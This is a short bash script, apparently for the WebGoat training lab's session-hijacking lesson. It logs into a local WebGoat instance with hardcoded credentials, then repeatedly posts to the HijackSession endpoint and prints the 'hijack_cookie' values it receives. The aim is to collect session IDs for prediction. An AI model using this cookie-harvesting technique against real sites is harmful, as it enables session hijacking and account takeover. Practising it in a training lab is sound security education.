#!/bin/bash

username=dangthe
password=123456

echo "Login to get session..."
curl -s -c cookie.txt -X POST "http://127.0.0.1:8080/WebGoat/login" \
-d "username=$username&password=$password" > /dev/null

echo "Start attacking..."

for i in $(seq 1 10); do

res=$(curl -i -s -b cookie.txt -X POST "http://127.0.0.1:8080/WebGoat/HijackSession/login" \
-d "username=$username&password=$password")

cookie=$(echo "$res" | grep "Set-Cookie: hijack_cookie" | cut -d'=' -f2 | cut -d';' -f1)

echo "Cookie: $cookie"

done